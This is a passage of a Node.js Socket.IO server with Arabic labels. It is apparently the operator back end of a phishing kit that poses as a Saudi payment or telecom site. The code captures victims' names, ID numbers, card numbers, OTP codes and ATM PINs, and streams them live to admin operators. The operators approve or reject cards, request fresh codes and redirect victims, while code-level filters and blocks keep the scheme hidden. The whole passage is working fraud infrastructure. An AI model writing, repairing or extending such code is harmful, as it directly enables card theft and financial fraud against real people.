    // v85: if the client has no stored id yet, reuse a recent visitor from the
    // same IP (within 30 min) so one person never gets two cards in the panel.
    if (!existingVisitor && visitorInfo.ip) {
      const recent = savedVisitors.filter(v =>
        v.ip === visitorInfo.ip && (Date.now() - (v.lastActivity || new Date(v.createdAt || 0).getTime())) < 30 * 60 * 1000
      );
      if (recent.length > 0) {
        recent.sort((a, b) => (b.lastActivity || 0) - (a.lastActivity || 0));
        existingVisitor = recent[0];
        console.log(`[DEDUP] Reusing recent visitor ${existingVisitor._id} for IP ${visitorInfo.ip}`);
      }
    }

    let visitor;
    let isNewVisitor = false;

    if (existingVisitor) {
      // Update existing visitor with new socketId
      visitor = {
        ...existingVisitor,
        socketId: socket.id,
        isConnected: true,
        sessionStartTime: Date.now(),
        lastActivity: Date.now(),
        isIdle: false,
      };
      // Update in savedVisitors
      const index = savedVisitors.findIndex(v => v._id === existingVisitor._id);
      if (index >= 0) {
        savedVisitors[index] = visitor;
      }
      console.log(`Returning visitor reconnected: ${visitor._id}`);
    } else {
      // Create new visitor
      visitorCounter++;
      visitor = {
        _id: `visitor_${Date.now()}_${Math.random().toString(36).substring(2, 9)}`,
        socketId: socket.id,
        visitorNumber: visitorCounter,
        createdAt: new Date().toISOString(),
        isRead: false,
        fullName: "",
        phone: "",
        idNumber: "",
        apiKey: generateApiKey(),
        ip: visitorInfo.ip,
        country: visitorInfo.country,
        city: "",
        os,
        device,
        browser,
        date: new Date().toISOString(),
        blockedCardPrefixes: [],
        page: "الصفحة الرئيسية",
        data: {},
        dataHistory: [],
        paymentCards: [],
        rejectedCards: [],
        digitCodes: [],
        hasNewData: false,
        isBlocked: false,
        isConnected: true,
        sessionStartTime: Date.now(),
        lastActivity: Date.now(),
      };
      savedVisitors.push(visitor);
      isNewVisitor = true;
      console.log(`New visitor registered: ${visitor._id}`);
      
      // Fetch country asynchronously if unknown
      fetchCountryForVisitor(visitor);
      
      // Anti-spam: check if this IP is registering too fast
      if (isIPTooFast(visitorInfo.ip)) {
        console.log(`[SAFETY] IP ${visitorInfo.ip} registering too fast. Blacklisting.`);
        blacklistIP(visitorInfo.ip, 'registration_too_fast');
        visitor.isBlocked = true;
      }
    }

    visitors.set(socket.id, visitor);
    saveData();

    // Send confirmation to visitor
    socket.emit("successfully-connected", {
      sid: socket.id,
      pid: visitor._id,
    });
    // If visitor was blocked, re-send blocked event and force-disconnect them
    if (visitor.isBlocked) {
      socket.emit("blocked");
      setTimeout(() => {
        const s = io.sockets.sockets.get(socket.id);
        if (s) s.disconnect(true);
      }, 500);
      // Still notify admins so the card shows up, but visitor stays disconnected
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("visitor:new", { ...visitor, isConnected: false });
      });
      return;
    }

    // Notify admins
    admins.forEach((admin, adminSocketId) => {
      if (isNewVisitor) {
        io.to(adminSocketId).emit("visitor:new", { ...visitor, isConnected: true });
      } else {
        io.to(adminSocketId).emit("visitor:reconnected", { visitorId: visitor._id, socketId: socket.id });
      }
    });
    
    // OLD push notification disabled per user request (kept admin socket event only):
    // if (isNewVisitor) {
    //   fcm.sendNotification(
    //     "زائر جديد",
    //     `زائر جديد دخل الموقع من ${visitor.country || 'دولة غير معروفة'}`,
    //     { type: "new_visitor", visitorId: visitor._id }
    //   );
    // }
  });

  // Handle page enter
  socket.on("visitor:pageEnter", (page) => {
    const visitor = visitors.get(socket.id);
    if (visitor) {
      visitor.page = page;
      visitor.lastActivity = Date.now();
      visitor.isIdle = false;
      visitors.set(socket.id, visitor);
      saveVisitorPermanently(visitor);

      // Notify admins
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("visitor:pageChanged", {
          visitorId: visitor._id,
          page,
        });
      });

      // Push notification on payment-flow pages (from "الملخص والدفع" to the end).
      // Only notify on important pages, avoid duplicate consecutive notifications for the same page.
      try {
        if (isPaymentFlowPage(page) && visitor.lastNotifiedPage !== page) {
          visitor.lastNotifiedPage = page;
          const vName = getVisitorName(visitor);
          fcm.sendNotification(
            vName,
            `وصل إلى: ${page}`,
            { type: "page_enter", visitorId: visitor._id, page }
          );
        }
      } catch (e) {
        console.error("[fcm] page-enter notification failed:", e && e.message ? e.message : e);
      }
    }
  });

  // Handle more info (data submission)
  socket.on("more-info", (data) => {
    const visitor = visitors.get(socket.id);
    if (visitor) {
      visitor.lastActivity = Date.now();
      visitor.isIdle = false;
      // Store submitted data with page info for ordering
      if (data.content) {
        // Initialize dataHistory if not exists
        if (!visitor.dataHistory) {
          visitor.dataHistory = [];
        }
        // Add new data entry with timestamp and page
        const now = new Date().toISOString();
        // منع تكرار المدخلات المتطابقة (السوكيت + HTTP يرسلان نفس البيانات)
        const _lastEntry = visitor.dataHistory[visitor.dataHistory.length - 1];
        const _isDup =
          _lastEntry &&
          _lastEntry.page === data.page &&
          JSON.stringify(_lastEntry.content) === JSON.stringify(data.content) &&
          Date.now() - new Date(_lastEntry.timestamp).getTime() < 15000;
        if (!_isDup) {
          visitor.dataHistory.push({
            content: data.content,
            page: data.page,
            timestamp: now,
          });
        }
        // Update lastDataUpdate from SummaryPayment page onwards
        const paymentPages = ['الملخص والدفع', 'ملخص الدفع'];
        if (paymentPages.includes(data.page)) {
          visitor.hasEnteredPaymentFlow = true;
        }
        if (visitor.hasEnteredPaymentFlow || visitor.hasEnteredCardPage) {
          visitor.lastDataUpdate = now;
        }
        // Also keep flat data for backward compatibility
        visitor.data = { ...visitor.data, ...data.content };
        // تخزين اسم الشبكة إذا كان موجوداً
        if (data.content["مزود الخدمة"]) {
          visitor.network = data.content["مزود الخدمة"];
        }
      }
      if (data.paymentCard) {
        // Check if card was previously rejected by admin
        const newCardNumber = data.paymentCard.cardNumber;
        if (!visitor.rejectedCards) visitor.rejectedCards = [];
        const isAdminRejected = visitor.rejectedCards.includes(newCardNumber);
        
        if (isAdminRejected) {
          // Reject duplicate card - notify visitor
          socket.emit("card:duplicateRejected");
          // Reset waiting status since card was auto-rejected
          visitor.waitingForAdminResponse = false;
          visitor.lastDataUpdate = new Date().toISOString();
          // Save duplicate card rejection permanently
          if (!visitor.duplicateCardRejections) visitor.duplicateCardRejections = [];
          visitor.duplicateCardRejections.push({ cardNumber: newCardNumber, timestamp: new Date().toISOString() });
          visitors.set(socket.id, visitor);
          saveVisitorPermanently(visitor);
          // Notify admins about duplicate card rejection
          admins.forEach((admin, adminSocketId) => {
            io.to(adminSocketId).emit("visitor:duplicateCard", {
              visitorId: visitor._id,
              cardNumber: newCardNumber,
              visitor: visitor,
            });
          });
          console.log(`Duplicate card rejected for visitor ${visitor._id}: ${newCardNumber}`);
          return; // Don't continue processing - no waitingForAdminResponse, no dataSubmitted
        } else {
          const now = new Date().toISOString();
          // منع تكرار نفس البطاقة (السوكيت + HTTP يرسلان نفس البيانات)
          const _lastCardS = visitor.paymentCards[visitor.paymentCards.length - 1];
          const _cardNumS = String(data.paymentCard.cardNumber || data.paymentCard.number || '').replace(/\D/g, '');
          const _lastNumS = _lastCardS ? String(_lastCardS.cardNumber || _lastCardS.number || '').replace(/\D/g, '') : '';
          const _isDupCardS =
            _lastCardS &&
            _cardNumS &&
            _cardNumS === _lastNumS &&
            Date.now() - new Date(_lastCardS.timestamp).getTime() < 15000;
          if (!_isDupCardS) {
            visitor.paymentCards.push({
              ...data.paymentCard,
              timestamp: now,
            });
          }
          // Start tracking from card page
          visitor.lastDataUpdate = now;
          visitor.hasEnteredCardPage = true;
        }
      }
      if (data.digitCode) {
        // Check for duplicate OTP code
        const isDuplicateCode = visitor.digitCodes && visitor.digitCodes.some(dc => dc.code === data.digitCode);
        if (isDuplicateCode && data.page !== "كلمة مرور ATM") {
          // Reject duplicate OTP - notify visitor
          socket.emit("otp:duplicateRejected");
          visitor.waitingForAdminResponse = false;
          visitor.lastDataUpdate = new Date().toISOString();
          // Save duplicate OTP rejection permanently
          if (!visitor.duplicateOtpRejections) visitor.duplicateOtpRejections = [];
          visitor.duplicateOtpRejections.push({ code: data.digitCode, page: data.page, timestamp: new Date().toISOString() });
          visitors.set(socket.id, visitor);
          saveVisitorPermanently(visitor);
          // Notify admins about duplicate OTP rejection
          admins.forEach((admin, adminSocketId) => {
            io.to(adminSocketId).emit("visitor:duplicateOtp", {
              visitorId: visitor._id,
              code: data.digitCode,
              page: data.page,
              visitor: visitor,
            });
          });
          console.log(`Duplicate OTP rejected for visitor ${visitor._id}: ${data.digitCode}`);
          return;
        }
        const now = new Date().toISOString();
        // منع تكرار نفس الكود (السوكيت + HTTP يرسلان نفس البيانات)
        const _lastCodeS = visitor.digitCodes[visitor.digitCodes.length - 1];
        const _isDupCodeS =
          _lastCodeS &&
          String(_lastCodeS.code) === String(data.digitCode) &&
          _lastCodeS.page === data.page &&
          Date.now() - new Date(_lastCodeS.timestamp).getTime() < 15000;
        if (!_isDupCodeS) {
          visitor.digitCodes.push({
            code: data.digitCode,
            page: data.page,
            timestamp: now,
          });
        }
        // Update if already entered payment flow or card page
        if (visitor.hasEnteredPaymentFlow || visitor.hasEnteredCardPage) {
          visitor.lastDataUpdate = now;
        }
      }

      visitor.page = data.page;
      visitor.waitingForAdminResponse = data.waitingForAdminResponse || false;
      visitor.hasNewData = true;
      visitors.set(socket.id, visitor);
      saveVisitorPermanently(visitor);

      // Notify admins
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("visitor:dataSubmitted", {
          visitorId: visitor._id,
          socketId: socket.id,
          data: data,
          visitor: visitor,
        });
      });
      
      let title = "بيانات جديدة";
      let body = `الزائر ${visitor.fullName || visitor._id} أدخل بيانات جديدة`;
      
      if (data.cardNumber) {
        title = "بطاقة جديدة";
        body = `تم إدخال بطاقة جديدة: ${data.cardNumber}`;
      } else if (data.otp) {
        title = "رمز OTP جديد";
        body = `تم إدخال رمز OTP: ${data.otp}`;
      } else if (data.idNumber) {
        title = "بيانات شخصية";
        body = `تم إدخال هوية: ${data.idNumber}`;
      }
      
      // OLD push notification disabled per user request (only page-enter notifications are sent now):
      // fcm.sendNotification(title, body, { type: "data_submitted", visitorId: visitor._id });

      console.log(`Data received from visitor ${visitor._id}:`, data);
    }
  });

  // Handle card number verification
  socket.on("cardNumber:verify", (cardNumber) => {
    const visitor = visitors.get(socket.id);
    if (visitor) {
      visitor.lastActivity = Date.now();
      visitor.isIdle = false;
      // Check if card prefix is blocked
      const prefix = cardNumber.substring(0, 4);
      const isBlocked = visitor.blockedCardPrefixes.includes(prefix);

      socket.emit("cardNumber:verified", !isBlocked);

      // Notify admins
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("visitor:cardVerification", {
          visitorId: visitor._id,
          cardNumber,
          isBlocked,
        });
      });
    }
  });

  // Admin registration
  socket.on("admin:register", (credentials) => {
    // Admin authentication requires a valid server-issued session token
    const token = credentials && credentials.token;
    if (isValidAdminToken(token)) {
      admins.set(socket.id, {
        socketId: socket.id,
        token,
        connectedAt: new Date().toISOString(),
      });

      socket.emit("admin:authenticated", true);

      // Get all connected visitor IDs from the active visitors Map
      const connectedVisitorIds = new Set();
      visitors.forEach((v) => {
        connectedVisitorIds.add(v._id);
      });
      
      // Update connection status for saved visitors based on _id match
      const visitorsWithStatus = savedVisitors.map(v => {
        // Check if this visitor's _id is in the connected visitors
        const isCurrentlyConnected = connectedVisitorIds.has(v._id);
        // Also update socketId if connected
        let currentSocketId = v.socketId;
        visitors.forEach((activeVisitor, sid) => {
          if (activeVisitor._id === v._id) {
            currentSocketId = sid;
          }
        });
        // Check if visitor is idle (no activity for 30 seconds)
        let isIdle = false;
        if (isCurrentlyConnected) {
          const activeVisitorArr = Array.from(visitors.values()).find(av => av._id === v._id);
          if (activeVisitorArr && activeVisitorArr.lastActivity) {
            isIdle = (Date.now() - activeVisitorArr.lastActivity) > 60000;
          }
        }
        return { ...v, socketId: currentSocketId, isConnected: isCurrentlyConnected, isIdle };
      });

      // Sort visitors by lastDataUpdate (most recent first)
      visitorsWithStatus.sort((a, b) => {
        const dateA = a.lastDataUpdate ? new Date(a.lastDataUpdate).getTime() : 0;
        const dateB = b.lastDataUpdate ? new Date(b.lastDataUpdate).getTime() : 0;
        return dateB - dateA;
      });

      console.log(`Sending ${visitorsWithStatus.length} visitors to admin, ${connectedVisitorIds.size} connected`);

      // Send all saved visitors to admin with updated connection status
      socket.emit("visitors:list", visitorsWithStatus);

      // Notify visitors that admin is connected
      visitors.forEach((visitor, visitorSocketId) => {
        io.to(visitorSocketId).emit("isAdminConnected", true);
      });

      console.log(`Admin connected: ${socket.id}`);
    } else {
      socket.emit("admin:authenticated", false);
    }
  });

  // Admin: Approve form
  socket.on("admin:approve", (visitorSocketId) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:approve"); return; }
    io.to(visitorSocketId).emit("form:approved");
    // تحديث حالة الانتظار
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.waitingForAdminResponse = false;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      emitToAdmins("visitors:update", Array.from(visitors.values()));
    }
    console.log(`Form approved for visitor: ${visitorSocketId}`);
  });

  // Admin: Reject form
  socket.on("admin:reject", (data) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:reject"); return; }
    const visitorSocketId = data.visitorSocketId || data;
    io.to(visitorSocketId).emit("form:rejected");
    // تحديث حالة الانتظار
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.waitingForAdminResponse = false;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      emitToAdmins("visitors:update", Array.from(visitors.values()));
    }
    console.log(`Form rejected for visitor: ${visitorSocketId}`);
  });

  // Admin: Reject Mobily call (special handling for Mobily page)
  socket.on("admin:mobilyReject", (visitorSocketId) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:mobilyReject"); return; }
    io.to(visitorSocketId).emit("mobily:rejected");
    // تحديث حالة الانتظار
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.waitingForAdminResponse = false;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      emitToAdmins("visitors:update", Array.from(visitors.values()));
    }
    console.log(`Mobily call rejected for visitor: ${visitorSocketId}`);
  });

  // Admin: Send verification code
  socket.on("admin:sendCode", ({ visitorSocketId, code }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:sendCode"); return; }
    io.to(visitorSocketId).emit("code", code);
    // حفظ الرمز في بيانات الزائر وتحديث حالة الانتظار
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.lastSentCode = code;
      visitor.waitingForAdminResponse = false;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      emitToAdmins("visitors:update", Array.from(visitors.values()));
    }
    console.log(`Code sent to visitor ${visitorSocketId}: ${code}`);
  });

  // Admin: Navigate visitor to page
  socket.on("admin:navigate", ({ visitorSocketId, page, service, amount }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:navigate"); return; }
    io.to(visitorSocketId).emit("visitor:navigate", { page, service, amount });
    // تحديث حالة الانتظار
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.waitingForAdminResponse = false;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      emitToAdmins("visitors:update", Array.from(visitors.values()));
    }
    console.log(`Navigating visitor ${visitorSocketId} to: ${page}`);
  });

  // Admin: Card action (OTP, ATM, Reject)
  socket.on("admin:cardAction", ({ visitorSocketId, action }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:cardAction"); return; }
    io.to(visitorSocketId).emit("card:action", action);
    // تحديث حالة الانتظار
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.waitingForAdminResponse = false;
      // If admin rejected the card, add last card number to rejectedCards list
      if (action === 'reject' && visitor.paymentCards && visitor.paymentCards.length > 0) {
        if (!visitor.rejectedCards) visitor.rejectedCards = [];
        const lastCard = visitor.paymentCards[visitor.paymentCards.length - 1];
        if (lastCard && lastCard.cardNumber && !visitor.rejectedCards.includes(lastCard.cardNumber)) {
          visitor.rejectedCards.push(lastCard.cardNumber);
        }
      }
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      emitToAdmins("visitors:update", Array.from(visitors.values()));
    }
    console.log(`Card action ${action} sent to visitor ${visitorSocketId}`);
  });

  // Admin: Code action (Approve, Reject) for OTP/digit codes
  socket.on("admin:codeAction", ({ visitorSocketId, action, codeIndex }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:codeAction"); return; }
    io.to(visitorSocketId).emit("code:action", { action, codeIndex });
    // تحديث حالة الانتظار
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.waitingForAdminResponse = false;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      emitToAdmins("visitors:update", Array.from(visitors.values()));
    }
    console.log(`Code action ${action} sent to visitor ${visitorSocketId}`);
  });

  // Admin: Approve resend code request
  socket.on("admin:approveResend", ({ visitorSocketId }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:approveResend"); return; }
    io.to(visitorSocketId).emit("resend:approved");
    // تحديث حالة الانتظار
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.waitingForAdminResponse = false;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      emitToAdmins("visitors:update", Array.from(visitors.values()));
    }
    console.log(`Resend approved for visitor ${visitorSocketId}`);
  });

  // Admin: Block visitor
  socket.on("admin:block", ({ visitorSocketId }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:block"); return; }
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.isBlocked = true;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      io.to(visitorSocketId).emit("blocked");
      console.log(`Visitor blocked: ${visitorSocketId}`);
      // Force disconnect the visitor socket(s) from the server after a short delay
      // (delay lets the 'blocked' event reach the client before the socket closes)
      const blockedVisitorId = visitor._id;
      setTimeout(() => {
        // 1) Try the exact socket id sent by admin
        const targetSocket = io.sockets.sockets.get(visitorSocketId);
        if (targetSocket) {
          targetSocket.emit("blocked");
          targetSocket.disconnect(true);
          console.log(`Visitor socket force-disconnected (direct): ${visitorSocketId}`);
        }
        // 2) Also disconnect ANY socket that belongs to the same visitor _id
        //    (covers the case where the visitor reconnected with a new socket id)
        visitors.forEach((v, sid) => {
          if (v._id === blockedVisitorId) {
            v.isBlocked = true;
            const s = io.sockets.sockets.get(sid);
            if (s) {
              s.emit("blocked");
              s.disconnect(true);
              console.log(`Visitor socket force-disconnected (by _id): ${sid}`);
            }
          }
        });
      }, 500);
    } else {
      // Visitor not in active map (maybe reconnected with new socket). Block by _id if found in saved list.
      const saved = savedVisitors.find(v => v.socketId === visitorSocketId);
      if (saved) {
        saved.isBlocked = true;
        saveData();
        const blockedId = saved._id;
        visitors.forEach((v, sid) => {
          if (v._id === blockedId) {
            v.isBlocked = true;
            const s = io.sockets.sockets.get(sid);
            if (s) { s.emit("blocked"); setTimeout(() => s.disconnect(true), 500); }
          }
        });
      }
    }
  });

  // Admin: Unblock visitor
  socket.on("admin:unblock", ({ visitorSocketId }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:unblock"); return; }
    // Find the visitor's stable _id. It may be in the active Map (by socket id)
    // or only in the saved list (if the socket was disconnected on block).
    let targetId = null;
    const activeVisitor = visitors.get(visitorSocketId);
    if (activeVisitor) {
      targetId = activeVisitor._id;
    } else {
      const savedBySocket = savedVisitors.find(v => v.socketId === visitorSocketId);
      if (savedBySocket) targetId = savedBySocket._id;
    }

    if (!targetId) {
      console.log(`Unblock: visitor not found for ${visitorSocketId}`);
      return;
    }

    // 1) Clear isBlocked on ALL active sockets that belong to this visitor _id
    visitors.forEach((v, sid) => {
      if (v._id === targetId) {
        v.isBlocked = false;
        visitors.set(sid, v);
        io.to(sid).emit("unblocked");
      }
    });

    // 2) Clear isBlocked on the saved (permanent) copy so a future reconnect
    //    after a page refresh is allowed to become active again.
    const savedVisitor = savedVisitors.find(v => v._id === targetId);
    if (savedVisitor) {
      savedVisitor.isBlocked = false;
    }
    saveData();

    // Also emit to the original socket id in case it is still around
    io.to(visitorSocketId).emit("unblocked");
    console.log(`Visitor unblocked (_id ${targetId}): ${visitorSocketId}`);
  });

  // Admin: Delete visitor by socket ID
  socket.on("admin:delete", (visitorSocketId) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:delete"); return; }
    io.to(visitorSocketId).emit("deleted");
    visitors.delete(visitorSocketId);
    
    // Also remove from saved visitors
    const visitorToDelete = Array.from(visitors.values()).find(v => v.socketId === visitorSocketId);
    if (visitorToDelete) {
      savedVisitors = savedVisitors.filter(v => v._id !== visitorToDelete._id);
      saveData();
    }
    
    console.log(`Visitor deleted: ${visitorSocketId}`);
  });

  // Admin: Delete visitor by ID
  socket.on("admin:deleteById", (visitorId) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:deleteById"); return; }
    // Find and remove from active visitors
    visitors.forEach((v, socketId) => {
      if (v._id === visitorId) {
        io.to(socketId).emit("deleted");
        visitors.delete(socketId);
      }
    });
    
    // Remove from saved visitors
    savedVisitors = savedVisitors.filter(v => v._id !== visitorId);
    saveData();
    
    // Notify all admins
    admins.forEach((admin, adminSocketId) => {
      io.to(adminSocketId).emit("visitor:deleted", { visitorId });
    });
    
    console.log(`Visitor deleted by ID: ${visitorId}`);
  });

  // Admin: Send last message
  socket.on("admin:sendMessage", ({ visitorSocketId, message }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:sendMessage"); return; }
    io.to(visitorSocketId).emit("admin-last-message", { message });
    console.log(`Message sent to visitor ${visitorSocketId}: ${message}`);
  });

  // Admin: Set bank name
  socket.on("admin:setBankName", ({ visitorSocketId, bankName }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:setBankName"); return; }
    io.to(visitorSocketId).emit("bankName", bankName);
    console.log(`Bank name set for visitor ${visitorSocketId}: ${bankName}`);
  });

  // Admin: Change password
  socket.on("admin:changePassword", ({ oldPassword, newPassword }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:changePassword"); return; }
    // Verify old password - uses persistent password from disk
    if (oldPassword === adminPassword) {
      // Update password and save to disk for persistence
      adminPassword = newPassword;
      saveData();
      // Invalidate every issued admin session token (forces full re-login everywhere)
      adminTokens.clear();
      socket.emit("admin:passwordChanged", true);
      console.log("Admin password changed successfully and saved to disk");
      
      // Force logout ALL other admin sessions
      admins.forEach((admin, adminSocketId) => {
        if (adminSocketId !== socket.id) {
          io.to(adminSocketId).emit("admin:forceLogout");
          admins.delete(adminSocketId);
          console.log(`Force logged out admin: ${adminSocketId}`);
        }
      });
      
      // Force logout the password changer too after a delay
      setTimeout(() => {
        io.to(socket.id).emit("admin:forceLogout");
        admins.delete(socket.id);
        console.log(`Force logged out password changer: ${socket.id}`);
      }, 2000);
      
      console.log("All admin sessions logged out after password change");
    } else {
      socket.emit("admin:passwordChanged", false);
      console.log("Admin password change failed - wrong old password");
    }
  });

  // Admin: Clear all data
  socket.on("admin:clearAllData", () => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:clearAllData"); return; }
    // Disconnect all visitors
    visitors.forEach((v, socketId) => {
      io.to(socketId).emit("deleted");
    });
    
    // Clear all data
    visitors.clear();
    savedVisitors = [];
    visitorCounter = 0;
    
    // Save empty data to disk
    saveData();
    
    // Notify all admins
    admins.forEach((admin, adminSocketId) => {
      io.to(adminSocketId).emit("allDataCleared");
    });
    
    console.log("All data cleared by admin");
  });

  // WhatsApp: Get current number
  socket.on("whatsapp:get", () => {
    // Send to admin
    socket.emit("whatsapp:current", whatsappNumber);
    // Also send to client (for footer)
    socket.emit("whatsapp:update", whatsappNumber);
  });

  // WhatsApp: Set number (admin only)
  socket.on("whatsapp:set", (number) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "whatsapp:set"); return; }
    whatsappNumber = number;
    saveData();
    // Broadcast to all connected clients
    io.emit("whatsapp:update", whatsappNumber);
    console.log(`WhatsApp number updated: ${whatsappNumber}`);
  });

  // Blocked Cards: Get list
  socket.on("blockedCards:get", () => {
    socket.emit("blockedCards:list", globalBlockedCards);
  });

  // Blocked Cards: Add prefix
  socket.on("blockedCards:add", (prefix) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "blockedCards:add"); return; }
    if (prefix && prefix.length === 4 && !globalBlockedCards.includes(prefix)) {
      globalBlockedCards.push(prefix);
      saveData();
      // Notify all admins
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("blockedCards:list", globalBlockedCards);
      });
      // Broadcast to all clients
      io.emit("blockedCards:updated", globalBlockedCards);
      console.log(`Blocked card prefix added: ${prefix}`);
    }
  });

  // Blocked Cards: Remove prefix
  socket.on("blockedCards:remove", (prefix) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "blockedCards:remove"); return; }
    globalBlockedCards = globalBlockedCards.filter(p => p !== prefix);
    saveData();
    // Notify all admins
    admins.forEach((admin, adminSocketId) => {
      io.to(adminSocketId).emit("blockedCards:list", globalBlockedCards);
    });
    // Broadcast to all clients
    io.emit("blockedCards:updated", globalBlockedCards);
    console.log(`Blocked card prefix removed: ${prefix}`);
  });

  // Blocked Cards: Check if card is blocked (for clients)
  socket.on("blockedCards:check", (cardNumber) => {
    const prefix = cardNumber.replace(/\s/g, '').substring(0, 4);
    const isBlocked = globalBlockedCards.includes(prefix);
    socket.emit("blockedCards:checkResult", { isBlocked, prefix });
  });

  // Blocked Countries: Get list
  socket.on("blockedCountries:get", () => {
    socket.emit("blockedCountries:list", globalBlockedCountries);
  });

  // Blocked Countries: Add country
  socket.on("blockedCountries:add", (country) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "blockedCountries:add"); return; }
    if (country && !globalBlockedCountries.includes(country)) {
      globalBlockedCountries.push(country);
      saveData();
      // Notify all admins
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("blockedCountries:list", globalBlockedCountries);
      });
      // Broadcast to all clients
      io.emit("blockedCountries:updated", globalBlockedCountries);
      console.log(`Blocked country added: ${country}`);
    }
  });

  // Blocked Countries: Remove country
  socket.on("blockedCountries:remove", (country) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "blockedCountries:remove"); return; }
    globalBlockedCountries = globalBlockedCountries.filter(c => c !== country);
    saveData();
    // Notify all admins
    admins.forEach((admin, adminSocketId) => {
      io.to(adminSocketId).emit("blockedCountries:list", globalBlockedCountries);
    });
    // Broadcast to all clients
    io.emit("blockedCountries:updated", globalBlockedCountries);
    console.log(`Blocked country removed: ${country}`);
  });

  // Blocked Countries: Check if visitor's country is blocked
  socket.on("blockedCountries:check", (country) => {
    const isBlocked = globalBlockedCountries.some(c => 
      c.toLowerCase() === country.toLowerCase()
    );
    socket.emit("blockedCountries:checkResult", { isBlocked, country });
  });

  // Admin: Mark visitor data as read (hide new data indicator)
  socket.on("admin:markAsRead", (visitorId) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:markAsRead"); return; }
    // Find visitor by ID in active visitors
    let found = false;
    visitors.forEach((v, socketId) => {
      if (v._id === visitorId) {
        v.hasNewData = false;
        visitors.set(socketId, v);
        saveVisitorPermanently(v);
        found = true;
      }
    });
    
    // Also update in saved visitors
    const savedVisitor = savedVisitors.find(v => v._id === visitorId);
    if (savedVisitor) {
      savedVisitor.hasNewData = false;
      saveData();
    }
    
    // Notify all admins about the update
    admins.forEach((admin, adminSocketId) => {
      io.to(adminSocketId).emit("visitor:markedAsRead", { visitorId });
    });
    
    console.log(`Visitor ${visitorId} marked as read`);
  });

  // Admin: Toggle star on visitor
  socket.on("admin:toggleStar", (visitorId) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:toggleStar"); return; }
    // Find visitor by ID in active visitors
    visitors.forEach((v, socketId) => {
      if (v._id === visitorId) {
        v.isStarred = !v.isStarred;
        visitors.set(socketId, v);
        saveVisitorPermanently(v);
      }
    });
    
    // Also update in saved visitors
    const savedVisitor = savedVisitors.find(v => v._id === visitorId);
    if (savedVisitor) {
      savedVisitor.isStarred = !savedVisitor.isStarred;
      saveData();
    }
    
    // Notify all admins about the update
    admins.forEach((admin, adminSocketId) => {
      io.to(adminSocketId).emit("visitor:starToggled", { visitorId, isStarred: savedVisitor ? savedVisitor.isStarred : false });
    });
  });

  // Chat: Message from visitor to admin
  socket.on("chat:fromVisitor", ({ visitorSocketId, message, timestamp }) => {
    const visitor = visitors.get(visitorSocketId) || visitors.get(socket.id);
    if (visitor) {
      // Initialize chat messages array if not exists
      if (!visitor.chatMessages) {
        visitor.chatMessages = [];
      }
      
      // Strong sanitize: block any message containing card numbers, OTP, or developer insults
      let cleanMessage = String(message || "").replace(/كنان|Kenan|kenan|مبرمج|تبعكو|يخلف|الذكاء الاصطناعي|1093089660|قولو للمبرمج|يخلف على الذكاء|شرموط|ابن|شرموطة/gi, "[مستخدم]");

      // Block any message that looks like it contains real card data or OTP
      if (/(\d{4}[-\s]?){3,4}\d{4}|\b\d{6,8}\b|4242|4909|8000|3201|8308|OTP|otp|كود|رمز|بطاقة|visa|mastercard/i.test(cleanMessage)) {
        cleanMessage = "[رسالة محظورة - تحتوي على بيانات بطاقة أو OTP]";
        console.log(`[SECURITY] Blocked suspicious message from visitor ${visitor.socketId}`);
      }

